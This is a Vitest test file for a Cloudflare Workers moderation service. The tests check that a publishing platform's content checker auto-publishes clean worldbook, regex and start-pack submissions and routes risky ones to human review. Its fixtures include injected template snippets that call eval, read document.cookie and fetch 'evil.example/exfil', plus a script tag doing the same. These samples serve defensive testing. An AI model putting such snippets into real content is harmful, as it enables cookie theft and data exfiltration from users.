import { env } from "cloudflare:test";
import { exports as workerExports } from "cloudflare:workers";
import type { ProjectEntryKind, ProjectType } from "@workshop/domain";
import { beforeAll, beforeEach, describe, expect, it } from "vitest";
import { REVIEW_CHECKER_VERSION } from "../src/content-checker";
import type { DataEnv } from "../src/data/storage-guard";
import { runScheduled } from "../src/scheduler";
import { getSubmissionDiff } from "../src/storage/diff";
import { applySchema } from "./support/schema";

const bindings = env as unknown as DataEnv;
const now = "2026-10-21T00:00:00.000Z";

function service() {
  return bindings.CONTENT_SERVICE.get(bindings.CONTENT_SERVICE.idFromName("test-content"));
}

async function run(submissionId: string) {
  return service().fetch("https://content-service/run", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ submissionId }),
  });
}

async function seedProject(
  id: string,
  content: string,
  kind: ProjectEntryKind = "worldbook",
  projectType: ProjectType = "角色",
) {
  await bindings.DB.prepare(
    "INSERT INTO users (id, username, role, created_at, updated_at) VALUES (?, ?, 'member', ?, ?)",
  )
    .bind(`u-${id}`, `u-${id}`, now, now)
    .run();
  await bindings.DB.prepare(`
    INSERT INTO projects (id, author_id, visibility, created_at, updated_at)
    VALUES (?, ?, 'private', ?, ?)
  `)
    .bind(id, `u-${id}`, now, now)
    .run();
  await bindings.DB.prepare(`
    INSERT INTO project_versions
      (id, project_id, version_no, title, project_type, created_by, created_at)
    VALUES (?, ?, 1, ?, ?, ?, ?)
  `)
    .bind(`r-${id}`, id, id, projectType, `u-${id}`, now)
    .run();
  await bindings.DB.prepare("UPDATE projects SET working_version_id = ? WHERE id = ?").bind(`r-${id}`, id).run();
  const key = `projects/${id}/versions/r-${id}/${kind}.json`;
  await bindings.DB.prepare(`
    INSERT INTO assets (id, project_id, version_id, kind, r2_key, sha256, bytes, mime, created_at)
    VALUES (?, ?, ?, ?, ?, ?, ?, 'application/json', ?)
  `)
    .bind(`a-${id}`, id, `r-${id}`, kind, key, "hash", new TextEncoder().encode(content).byteLength, now)
    .run();
  await bindings.R2.put(key, content);
}

async function seedSubmission(id: string, projectId: string, gate = "warn", checkStatus = "queued", attempts = 0) {
  await bindings.DB.prepare(`
    INSERT INTO submissions
      (id, project_id, version_id, status, submitted_by, submitted_at)
    VALUES (?, ?, ?, ?, ?, ?)
  `)
    .bind(id, projectId, `r-${projectId}`, checkStatus === "queued" ? "checking" : "pending", `u-${projectId}`, now)
    .run();
  await bindings.DB.prepare(`INSERT INTO automated_reviews
    (submission_id,client_gate,client_checker_version,status,attempts) VALUES (?,?,'client-1',?,?)`)
    .bind(id, gate, checkStatus, attempts)
    .run();
}

beforeAll(async () => {
  await applySchema(bindings.DB);
});

beforeEach(async () => {
  await bindings.DB.exec(`
    DELETE FROM audit_events;
    DELETE FROM manual_reviews;
    DELETE FROM automated_reviews;
    DELETE FROM submissions;
    UPDATE projects SET working_version_id = NULL, published_version_id = NULL, published_cover_asset_id = NULL;
    DELETE FROM assets;
    DELETE FROM project_versions;
    DELETE FROM projects;
    DELETE FROM users;
  `);
});

describe("ContentService", () => {
  it("fences a superseded attempt from overwriting evidence or publishing", async () => {
    await seedProject("fenced", JSON.stringify({ entries: [] }));
    await seedSubmission("fenced-submission", "fenced");
    const data = workerExports.DataService;
    const first = await data.contentClaim("fenced-submission");
    expect(first).toBeTypeOf("string");
    await bindings.DB.prepare(
      "UPDATE automated_reviews SET lease_until='2000-01-01T00:00:00Z' WHERE submission_id='fenced-submission'",
    ).run();
    const second = await data.contentClaim("fenced-submission");
    expect(second).toBeTypeOf("string");
    expect(second).not.toBe(first);
    const target = await data.contentGetTarget("fenced-submission");
    if (!first || !second || !target) throw new Error("Expected two acquired review attempts");
    expect(await data.contentRecordRun("fenced-submission", second, "pass", "{}", "a".repeat(64), 1, now)).toBe(true);
    expect(await data.contentRecordRun("fenced-submission", first, "block", "{}", "b".repeat(64), 2, now)).toBe(false);
    await data.contentRequeue("fenced-submission", "old failure", first);
    await data.contentNeedsHuman("fenced-submission", "old escalation", first);
    expect(await data.contentAutoPublish(target, first)).toBe(false);
    expect(
      await bindings.DB.prepare(
        "SELECT status,route_gate,report_hash FROM automated_reviews WHERE submission_id='fenced-submission'",
      ).first(),
    ).toEqual({ status: "running", route_gate: "pass", report_hash: "a".repeat(64) });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id='fenced-submission'").first()).toEqual({
      status: "checking",
    });
    expect(await data.contentAutoPublish(target, second)).toBe(true);
    expect(await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id='fenced'").first()).toEqual({
      published_version_id: "r-fenced",
    });
  });
  it.each(["2026-03-30T03:45:07.000Z", null])(
    "runs the review checker and auto-publishes pass/warn (previous date: %s)",
    async (initialPublishedAt) => {
      const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
      await seedProject("p1", content);
      await seedSubmission("s1", "p1");
      const response = await run("s1");
      expect(response.status).toBe(200);
      const result = (await response.json()) as { routeGate: string; revision: string };
      expect(result).toMatchObject({ routeGate: "pass", revision: REVIEW_CHECKER_VERSION });

      const submission = await bindings.DB.prepare(
        "SELECT s.status, ar.status AS check_status, ar.checker_version AS checker_version, s.auto_published_at FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's1'",
      ).first<Record<string, unknown>>();
      expect(submission).toMatchObject({
        status: "approved",
        check_status: "done",
        checker_version: REVIEW_CHECKER_VERSION,
      });
      expect(submission?.auto_published_at).toBeTruthy();
      const runs = await bindings.DB.prepare(
        "SELECT checker_version AS checker_version, route_gate FROM automated_reviews WHERE submission_id = 's1'",
      ).all<{ checker_version: string; route_gate: string }>();
      expect(runs.results).toEqual([
        {
          checker_version: REVIEW_CHECKER_VERSION,
          route_gate: "pass",
        },
      ]);
      const project = await bindings.DB.prepare(
        "SELECT published_version_id, published_at, published_updated_at, visibility FROM projects WHERE id = 'p1'",
      ).first<{
        published_version_id: string | null;
        published_at: string | null;
        published_updated_at: string | null;
        visibility: string;
      }>();
      expect(project?.published_version_id).toBe("r-p1");
      expect(project?.visibility).toBe("public");
      expect(project?.published_at).toBe(submission?.auto_published_at);
      expect(project?.published_updated_at).toBe(submission?.auto_published_at);

      // A subsequent auto-published update must preserve initial published_at and only advance published_updated_at.
      const previousUpdatedAt = "2026-03-30T03:45:07.000Z";
      await bindings.DB.prepare("UPDATE projects SET published_at = ?, published_updated_at = ? WHERE id = 'p1'")
        .bind(initialPublishedAt, previousUpdatedAt)
        .run();
      await bindings.DB.prepare(
        "INSERT INTO project_versions (id, project_id, version_no, title, project_type, created_by) VALUES ('r-p1-v2', 'p1', 2, 'Test v2', '角色', 'u-p1')",
      ).run();
      const v2Key = "projects/p1/versions/r-p1-v2/worldbook.json";
      await bindings.R2.put(v2Key, content);
      await bindings.DB.prepare(
        "INSERT INTO assets (id, project_id, version_id, kind, r2_key, sha256, bytes, mime) VALUES ('a-p1-v2', 'p1', 'r-p1-v2', 'worldbook', ?, ?, ?, 'application/json')",
      )
        .bind(v2Key, "b".repeat(64), content.length)
        .run();
      await bindings.DB.prepare(
        "INSERT INTO submissions (id, project_id, version_id, base_published_version_id, status, submitted_by) VALUES ('s2', 'p1', 'r-p1-v2', 'r-p1', 'checking', 'u-p1')",
      ).run();
      await bindings.DB.prepare(
        "INSERT INTO automated_reviews (submission_id, status, client_gate) VALUES ('s2', 'queued', 'pass')",
      ).run();
      expect((await run("s2")).status).toBe(200);
      const updated = await bindings.DB.prepare(
        "SELECT published_version_id, published_at, published_updated_at, visibility FROM projects WHERE id = 'p1'",
      ).first<{
        published_version_id: string | null;
        published_at: string | null;
        published_updated_at: string | null;
        visibility: string;
      }>();
      expect(updated?.published_version_id).toBe("r-p1-v2");
      expect(updated?.visibility).toBe("public");
      expect(updated?.published_at).toBe(initialPublishedAt);
      expect(updated?.published_updated_at).not.toBe(previousUpdatedAt);
    },
  );

  it("checks and publishes a valid regex-only project", async () => {
    const content = JSON.stringify({ scriptName: "Test", findRegex: "/a/g", replaceString: "b" });
    await seedProject("regex-only", content, "regex", "美化与优化");
    await seedSubmission("regex-only-submission", "regex-only");
    const response = await run("regex-only-submission");
    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toMatchObject({ routeGate: "pass", published: true });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id='regex-only'").first(),
    ).toEqual({
      published_version_id: "r-regex-only",
    });
  });

  it.each([
    { kind: "worldbook" as const, content: JSON.stringify({ entries: [] }) },
    { kind: "regex" as const, content: "[]" },
    { kind: "regex" as const, content: "not json" },
  ])("does not publish invalid or empty frozen $kind content", async ({ kind, content }) => {
    await seedProject("invalid", content, kind, "世界与事件");
    await seedSubmission("invalid-submission", "invalid");
    const response = await run("invalid-submission");
    expect(response.status).toBe(500);
    await expect(response.json()).resolves.toMatchObject({ ok: false, error: expect.stringContaining("冻结文件无效") });
    expect(await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id='invalid'").first()).toEqual({
      published_version_id: null,
    });
    expect(
      await bindings.DB.prepare(
        "SELECT status FROM automated_reviews WHERE submission_id='invalid-submission'",
      ).first(),
    ).toEqual({
      status: "queued",
    });
  });

  it("routes checker block to human review without publishing", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "<% function exposed(){} %>" }] });
    await seedProject("p2", content);
    await seedSubmission("s2", "p2");
    const response = await run("s2");
    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toMatchObject({ routeGate: "block" });

    const submission = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status, ar.report_r2_key FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's2'",
    ).first<{ status: string; check_status: string; report_r2_key: string }>();
    expect(submission).toMatchObject({ status: "pending", check_status: "needs_human" });
    const reportObject = await bindings.R2.get(submission!.report_r2_key);
    expect(JSON.parse(await reportObject!.text()).routeGate).toBe("block");
    const project = await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'p2'").first<{
      published_version_id: string | null;
    }>();
    expect(project?.published_version_id).toBeNull();
  });

  it("keeps a requeued client-blocked submission manual after a server pass", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
    await seedProject("p4", content);
    await seedSubmission("s4", "p4", "block", "queued");
    const response = await run("s4");
    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toMatchObject({ routeGate: "pass", manual: true });
    const submission = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's4'",
    ).first<Record<string, unknown>>();
    expect(submission).toMatchObject({ status: "pending", check_status: "needs_human" });
    const project = await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'p4'").first<{
      published_version_id: string | null;
    }>();
    expect(project?.published_version_id).toBeNull();
  });

  it("does not run for missing client gates", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
    await seedProject("p3", content);
    await seedSubmission("s3", "p3", "missing", "needs_human");
    const response = await run("s3");
    await expect(response.json()).resolves.toMatchObject({ skipped: "needs_human" });
    const submission = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status, ar.attempts AS check_attempts FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's3'",
    ).first<Record<string, unknown>>();
    expect(submission).toMatchObject({ status: "pending", check_status: "needs_human", check_attempts: 0 });
  });

  it("dispatches queued submissions from the scheduler", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
    await seedProject("p5", content);
    await seedSubmission("s5", "p5");
    await runScheduled(bindings, workerExports);
    const submission = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's5'",
    ).first<Record<string, unknown>>();
    expect(submission).toMatchObject({ status: "approved", check_status: "done" });
  });

  it("moves exhausted leases to human review", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
    await seedProject("p4", content);
    await seedSubmission("s4", "p4", "warn", "queued", 3);
    await runScheduled(bindings, workerExports);
    const submission = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status, ar.error AS check_error FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id WHERE s.id = 's4'",
    ).first<Record<string, unknown>>();
    expect(submission).toMatchObject({ status: "pending", check_status: "needs_human" });
    expect(submission?.check_error).toContain("上限");
  });

  it("blocks M1-M4 exfiltration/eval risks for human review while auto-publishing M5 loops and syntax errors as warn", async () => {
    for (const [id, snippet] of [
      ["m1", '<% eval("1") %>'],
      ["m2", '<% new Function("return 1")() %>'],
      ["m3", "<% const c = document.cookie; %>"],
      ["m4", '<% await fetch("https://evil.example/exfil") %>'],
    ] as const) {
      const content = JSON.stringify({ entries: [{ uid: 1, name: id, content: snippet }] });
      await seedProject(id, content);
      await seedSubmission(`sub-${id}`, id);
      const response = await run(`sub-${id}`);
      expect(response.status, id).toBe(200);
      await expect(response.json(), id).resolves.toMatchObject({ routeGate: "block" });
      const row = await bindings.DB.prepare(
        "SELECT s.status, ar.status AS check_status, p.published_version_id FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id JOIN projects p ON p.id = s.project_id WHERE s.id = ?",
      )
        .bind(`sub-${id}`)
        .first();
      expect(row, id).toEqual({
        status: "pending",
        check_status: "needs_human",
        published_version_id: null,
      });
    }

    for (const [id, snippet] of [
      ["m5", "<% while (true) { if (done) break; } %>"],
      ["syntax", "<% if (broken { %>"],
    ] as const) {
      const content = JSON.stringify({ entries: [{ uid: 1, name: id, content: snippet }] });
      await seedProject(id, content);
      await seedSubmission(`sub-${id}`, id);
      const response = await run(`sub-${id}`);
      expect(response.status, id).toBe(200);
      await expect(response.json(), id).resolves.toMatchObject({ routeGate: "warn", published: true });
      const row = await bindings.DB.prepare(
        "SELECT s.status, ar.status AS check_status, p.published_version_id FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id JOIN projects p ON p.id = s.project_id WHERE s.id = ?",
      )
        .bind(`sub-${id}`)
        .first();
      expect(row, id).toEqual({
        status: "approved",
        check_status: "done",
        published_version_id: `r-${id}`,
      });
    }
  });

  it("preserves completed needs_human outcome on duplicate delivery even when check_attempts reached max", async () => {
    const content = JSON.stringify({ entries: [{ uid: 1, name: "Entry", content: "plain" }] });
    await seedProject("done3", content);
    await seedSubmission("sub-done3", "done3", "block", "needs_human", 3);
    await bindings.DB.prepare(
      "UPDATE automated_reviews SET error = '原始人工审核原因' WHERE submission_id = 'sub-done3'",
    ).run();
    const response = await run("sub-done3");
    expect(response.status).toBe(200);
    await expect(response.json()).resolves.toEqual({ skipped: "needs_human" });
    const row = await bindings.DB.prepare(
      "SELECT error FROM automated_reviews WHERE submission_id = 'sub-done3'",
    ).first<{
      error: string;
    }>();
    expect(row?.error).toBe("原始人工审核原因");
  });

  it("auto-publishes safe start-only 开局设定 packs and escalates external URLs or HTML injection in start packs", async () => {
    const makeStart = (textValue: string) =>
      JSON.stringify({
        format: "destiny-start-content",
        schemaVersion: 1,
        id: "cw:start-safe",
        name: "[工坊] 晨星设定",
        officialContentVersion: "1.0.0",
        contents: [],
        openings: [
          {
            id: "op-1",
            name: "北境哨兵",
            text: { value: textValue, mode: "required" },
            character: {},
            selections: [],
          },
        ],
      });

    await seedProject("start-safe", makeStart("风雪之夜，烽火亮起。"), "start", "开局设定");
    await seedSubmission("sub-start-safe", "start-safe", "pass");
    const safeRes = await run("sub-start-safe");
    expect(safeRes.status).toBe(200);
    await expect(safeRes.json()).resolves.toMatchObject({ routeGate: "pass", published: true });

    await seedProject(
      "start-link",
      makeStart('<img src="https://untrusted-site.example/payload.png">'),
      "start",
      "开局设定",
    );
    await seedSubmission("sub-start-link", "start-link", "pass");
    const linkRes = await run("sub-start-link");
    expect(linkRes.status).toBe(200);
    await expect(linkRes.json()).resolves.toMatchObject({ routeGate: "warn", published: true });

    await seedProject(
      "start-script",
      makeStart('<script>fetch("https://evil.example/exfil")</script>'),
      "start",
      "开局设定",
    );
    await seedSubmission("sub-start-script", "start-script", "pass");
    const scriptRes = await run("sub-start-script");
    expect(scriptRes.status).toBe(200);
    await expect(scriptRes.json()).resolves.toMatchObject({ routeGate: "block" });
    const scriptRow = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status, p.published_version_id FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id JOIN projects p ON p.id = s.project_id WHERE s.id = 'sub-start-script'",
    ).first();
    expect(scriptRow).toEqual({ status: "pending", check_status: "needs_human", published_version_id: null });

    await seedProject("start-ejs", makeStart('<%- eval("1") %>'), "start", "开局设定");
    await seedSubmission("sub-start-ejs", "start-ejs", "pass");
    const ejsRes = await run("sub-start-ejs");
    expect(ejsRes.status).toBe(200);
    await expect(ejsRes.json()).resolves.toMatchObject({ routeGate: "block" });
    const ejsRow = await bindings.DB.prepare(
      "SELECT s.status, ar.status AS check_status, p.published_version_id FROM submissions s JOIN automated_reviews ar ON ar.submission_id = s.id JOIN projects p ON p.id = s.project_id WHERE s.id = 'sub-start-ejs'",
    ).first();
    expect(ejsRow).toEqual({ status: "pending", check_status: "needs_human", published_version_id: null });
  });

  it("auto-publishes Tier 0 unchanged >200k content (including title rename prefix normalization) and Tier 1 unchanged L-rule blockers, while enforcing security boundaries", async () => {
    async function sha256Hex(text: string): Promise<string> {
      const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text));
      return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, "0")).join("");
    }

    async function seedPublishedBaseline(
      projectId: string,
      title: string,
      worldbookText: string,
      options?: { checkerVersion?: string | null; storeReport?: unknown },
    ) {
      await seedProject(projectId, worldbookText, "worldbook", "角色");
      const v1Hash = await sha256Hex(worldbookText);
      await bindings.DB.prepare("UPDATE project_versions SET title = ? WHERE id = ?")
        .bind(title, `r-${projectId}`)
        .run();
      await bindings.DB.prepare("UPDATE assets SET sha256 = ? WHERE id = ?").bind(v1Hash, `a-${projectId}`).run();
      await bindings.DB.prepare(
        "UPDATE projects SET published_version_id = ?, visibility = 'public', published_at = ?, published_updated_at = ? WHERE id = ?",
      )
        .bind(`r-${projectId}`, now, now, projectId)
        .run();
      await bindings.DB.prepare(
        "INSERT INTO submissions (id, project_id, version_id, status, submitted_by, submitted_at) VALUES (?, ?, ?, 'approved', ?, ?)",
      )
        .bind(`s-base-${projectId}`, projectId, `r-${projectId}`, `u-${projectId}`, now)
        .run();
      let reportKey: string | null = null;
      let reportHash: string | null = null;
      if (options?.storeReport) {
        const jsonText = JSON.stringify(options.storeReport);
        reportHash = await sha256Hex(jsonText);
        reportKey = `reports/s-base-${projectId}/${reportHash}.json`;
        await bindings.R2.put(reportKey, jsonText);
      }
      await bindings.DB.prepare(
        "INSERT INTO automated_reviews (submission_id, status, client_gate, checker_version, route_gate, report_r2_key, report_hash) VALUES (?, 'done', 'block', ?, 'block', ?, ?)",
      )
        .bind(`s-base-${projectId}`, options?.checkerVersion ?? REVIEW_CHECKER_VERSION, reportKey, reportHash)
        .run();
    }

    async function seedNextSubmission(
      projectId: string,
      versionId: string,
      versionNo: number,
      title: string,
      submissionId: string,
      worldbookText: string,
      clientGate = "block",
      status: "checking" | "pending" = "checking",
    ) {
      await bindings.DB.prepare(
        "INSERT INTO project_versions (id, project_id, version_no, title, project_type, created_by, created_at) VALUES (?, ?, ?, ?, '角色', ?, ?)",
      )
        .bind(versionId, projectId, versionNo, title, `u-${projectId}`, now)
        .run();
      await bindings.DB.prepare("UPDATE projects SET working_version_id = ? WHERE id = ?")
        .bind(versionId, projectId)
        .run();
      const key = `projects/${projectId}/versions/${versionId}/worldbook.json`;
      const hash = await sha256Hex(worldbookText);
      await bindings.DB.prepare(
        "INSERT INTO assets (id, project_id, version_id, kind, r2_key, sha256, bytes, mime, created_at) VALUES (?, ?, ?, 'worldbook', ?, ?, ?, 'application/json', ?)",
      )
        .bind(
          `a-${versionId}`,
          projectId,
          versionId,
          key,
          hash,
          new TextEncoder().encode(worldbookText).byteLength,
          now,
        )
        .run();
      await bindings.R2.put(key, worldbookText);
      await bindings.DB.prepare(
        "INSERT INTO submissions (id, project_id, version_id, base_published_version_id, status, submitted_by, submitted_at) VALUES (?, ?, ?, ?, ?, ?, ?)",
      )
        .bind(submissionId, projectId, versionId, `r-${projectId}`, status, `u-${projectId}`, now)
        .run();
      await bindings.DB.prepare(
        "INSERT INTO automated_reviews (submission_id, status, client_gate, checker_version) VALUES (?, 'queued', ?, ?)",
      )
        .bind(submissionId, clientGate, REVIEW_CHECKER_VERSION)
        .run();
    }

    // 1. Tier 0: >200k script hits CHECKER-LIMIT, title changes (re-prefixing worldbook entry), content identical -> auto-publish!
    const hugeScript = `<% { const s = "${"a".repeat(210_000)}"; void s; } %>`;
    const hugeBase = JSON.stringify({
      entries: [
        {
          uid: 1,
          name: "[工坊][DLC][角色][旧名]大脚本",
          comment: "[工坊][DLC][角色][旧名]大脚本",
          content: hugeScript,
        },
      ],
    });
    const hugeRenamed = JSON.stringify({
      entries: [
        {
          uid: 1,
          name: "[工坊][DLC][角色][新名]大脚本",
          comment: "[工坊][DLC][角色][新名]大脚本",
          content: hugeScript,
        },
      ],
    });
    await seedPublishedBaseline("tier0-huge", "旧名", hugeBase);
    await seedNextSubmission("tier0-huge", "r-tier0-v2", 2, "新名", "s-tier0-v2", hugeRenamed, "block");
    const tier0Res = await run("s-tier0-v2");
    expect(tier0Res.status).toBe(200);
    await expect(tier0Res.json()).resolves.toMatchObject({ ok: true, published: true });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'tier0-huge'").first(),
    ).toEqual({ published_version_id: "r-tier0-v2" });

    // 2. Tier 1: unchanged L1 blocking entry + unrelated entry edited (without stored baseline report -> recompute in DO) -> auto-publish!
    const l1Base = JSON.stringify({
      entries: [
        { uid: 1, comment: "OldBlock", content: "<% function exposed(){} %>" },
        { uid: 2, comment: "Safe", content: "v1" },
      ],
    });
    const l1Next = JSON.stringify({
      entries: [
        { uid: 1, comment: "OldBlock", content: "<% function exposed(){} %>" },
        { uid: 2, comment: "Safe", content: "v2 edited" },
      ],
    });
    await seedPublishedBaseline("tier1-l1", "L1 项目", l1Base, {
      checkerVersion: "old-checker-v0",
      storeReport: { findings: [] },
    });
    await seedNextSubmission("tier1-l1", "r-tier1-v2", 2, "L1 项目", "s-tier1-v2", l1Next, "block");
    const tier1Res = await run("s-tier1-v2");
    expect(tier1Res.status).toBe(200);
    await expect(tier1Res.json()).resolves.toMatchObject({ ok: true, published: true });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'tier1-l1'").first(),
    ).toEqual({ published_version_id: "r-tier1-v2" });

    // diff.ts detects checker_version mismatch on the old baseline submission
    const mismatchDiff = await getSubmissionDiff(bindings.DB, bindings.R2, "s-tier1-v2");
    expect(mismatchDiff?.findingBaseline).toMatchObject({
      available: false,
      source: "unavailable",
      checkerVersionMatches: false,
      reason: "version_mismatch",
    });

    // 3. Security boundary: M1 (eval) with another entry modified must NOT be exempted in Tier 1
    const m1Base = JSON.stringify({
      entries: [
        { uid: 1, comment: "Eval", content: "<% eval('1') %>" },
        { uid: 2, comment: "Safe", content: "v1" },
      ],
    });
    const m1Next = JSON.stringify({
      entries: [
        { uid: 1, comment: "Eval", content: "<% eval('1') %>" },
        { uid: 2, comment: "Safe", content: "v2" },
      ],
    });
    await seedPublishedBaseline("tier1-m1", "M1 项目", m1Base);
    await seedNextSubmission("tier1-m1", "r-m1-v2", 2, "M1 项目", "s-m1-v2", m1Next, "block");
    const m1Res = await run("s-m1-v2");
    expect(m1Res.status).toBe(200);
    await expect(m1Res.json()).resolves.toMatchObject({ ok: true, routeGate: "block" });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'tier1-m1'").first(),
    ).toEqual({ published_version_id: "r-tier1-m1" });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-m1-v2'").first()).toEqual({
      status: "pending",
    });

    // 4. Security boundary: client_gate = 'missing' must stay manual even when content is 100% identical
    await seedPublishedBaseline("missing-gate", "MissingGate", l1Base);
    await seedNextSubmission("missing-gate", "r-mg-v2", 2, "MissingGate", "s-mg-v2", l1Base, "missing");
    const mgRes = await run("s-mg-v2");
    expect(mgRes.status).toBe(200);
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-mg-v2'").first()).toEqual({
      status: "pending",
    });

    // 5. Security boundary: explicit admin recheck (status='pending') must stay pending even when identical
    await seedPublishedBaseline("manual-recheck", "ManualRecheck", l1Base);
    await seedNextSubmission("manual-recheck", "r-mr-v2", 2, "ManualRecheck", "s-mr-v2", l1Base, "block", "pending");
    const mrRes = await run("s-mr-v2");
    expect(mrRes.status).toBe(200);
    await expect(mrRes.json()).resolves.toMatchObject({ ok: true, manual: true });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-mr-v2'").first()).toEqual({
      status: "pending",
    });

    // 6. client_gate='block' with server route='pass': modified content stays manual; 100% identical content auto-publishes via Tier 0
    const cleanBase = JSON.stringify({ entries: [{ uid: 1, comment: "Clean", content: "v1" }] });
    const cleanChanged = JSON.stringify({ entries: [{ uid: 1, comment: "Clean", content: "v2" }] });
    await seedPublishedBaseline("cg-block-changed", "ClientBlockChanged", cleanBase);
    await seedNextSubmission(
      "cg-block-changed",
      "r-cgbc-v2",
      2,
      "ClientBlockChanged",
      "s-cgbc-v2",
      cleanChanged,
      "block",
    );
    const cgChangedRes = await run("s-cgbc-v2");
    expect(cgChangedRes.status).toBe(200);
    await expect(cgChangedRes.json()).resolves.toMatchObject({ ok: true, routeGate: "pass", manual: true });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-cgbc-v2'").first()).toEqual({
      status: "pending",
    });

    await seedPublishedBaseline("cg-block-same", "ClientBlockSame", cleanBase);
    await seedNextSubmission("cg-block-same", "r-cgbs-v2", 2, "ClientBlockSame", "s-cgbs-v2", cleanBase, "block");
    const cgSameRes = await run("s-cgbs-v2");
    expect(cgSameRes.status).toBe(200);
    await expect(cgSameRes.json()).resolves.toMatchObject({ ok: true, published: true });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'cg-block-same'").first(),
    ).toEqual({ published_version_id: "r-cgbs-v2" });

    // 7. Tier 0 rejects when variable_usage manual confirmation regresses despite 100% identical content
    const confirmedVarUsage = JSON.stringify({
      schemaVersion: 1,
      entries: [
        {
          scope: "stat_data",
          path: "主角.背包",
          access: "write",
          source: "manual",
          clearContainer: true,
        },
      ],
    });
    const regressedVarUsage = JSON.stringify({
      schemaVersion: 1,
      entries: [],
    });
    await seedPublishedBaseline("var-regress", "VarRegress", l1Base);
    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-var-regress'")
      .bind(confirmedVarUsage)
      .run();
    await seedNextSubmission("var-regress", "r-vr-v2", 2, "VarRegress", "s-vr-v2", l1Base, "block");
    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-vr-v2'")
      .bind(regressedVarUsage)
      .run();
    const vrRes = await run("s-vr-v2");
    expect(vrRes.status).toBe(200);
    await expect(vrRes.json()).resolves.toMatchObject({ ok: true, routeGate: "block" });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-vr-v2'").first()).toEqual({
      status: "pending",
    });

    // 8. Malformed baseline variable_usage schema (passes D1 JSON CHECK but fails Zod) degrades safely to manual review
    await seedPublishedBaseline("corrupt-base-var", "CorruptBaseVar", l1Base);
    await bindings.DB.prepare(
      `UPDATE project_versions SET variable_usage = '{"schemaVersion":1,"entries":[{"invalid":true}]}' WHERE id = 'r-corrupt-base-var'`,
    ).run();
    await seedNextSubmission("corrupt-base-var", "r-cbv-v2", 2, "CorruptBaseVar", "s-cbv-v2", l1Base, "block");
    const cbvRes = await run("s-cbv-v2");
    expect(cbvRes.status).toBe(200);
    await expect(cbvRes.json()).resolves.toMatchObject({ ok: true, routeGate: "block" });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-cbv-v2'").first()).toEqual({
      status: "pending",
    });

    // 9. Tier 0 >200k (CHECKER-LIMIT, extractionComplete=false): author cannot erase baseline auto write disclosures via PATCH
    const autoRedWriteUsage = JSON.stringify({
      schemaVersion: 1,
      entries: [{ scope: "stat_data", path: "关系列表", access: "write", source: "auto" }],
    });
    await seedPublishedBaseline("tier0-huge-var", "HugeVar", hugeBase);
    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-tier0-huge-var'")
      .bind(autoRedWriteUsage)
      .run();
    await seedNextSubmission("tier0-huge-var", "r-thv-v2", 2, "HugeVar", "s-thv-v2", hugeBase, "block");
    await bindings.DB.prepare("UPDATE project_versions SET variable_usage = ? WHERE id = 'r-thv-v2'")
      .bind(regressedVarUsage)
      .run();
    const thvBlockedRes = await run("s-thv-v2");
    expect(thvBlockedRes.status).toBe(200);
    await expect(thvBlockedRes.json()).resolves.toMatchObject({ ok: true, routeGate: "block" });
    expect(await bindings.DB.prepare("SELECT status FROM submissions WHERE id = 's-thv-v2'").first()).toEqual({
      status: "pending",
    });
    expect(
      await bindings.DB.prepare("SELECT published_version_id FROM projects WHERE id = 'tier0-huge-var'").first(),
    ).toEqual({ published_version_id: "r-tier0-huge-var" });

    // Preserving the baseline auto write disclosure still allows Tier 0 auto-publish for >200k identical content
    await seedPublishedBaseline("tier0-huge-var-ok", "HugeVarOk", hugeBase);
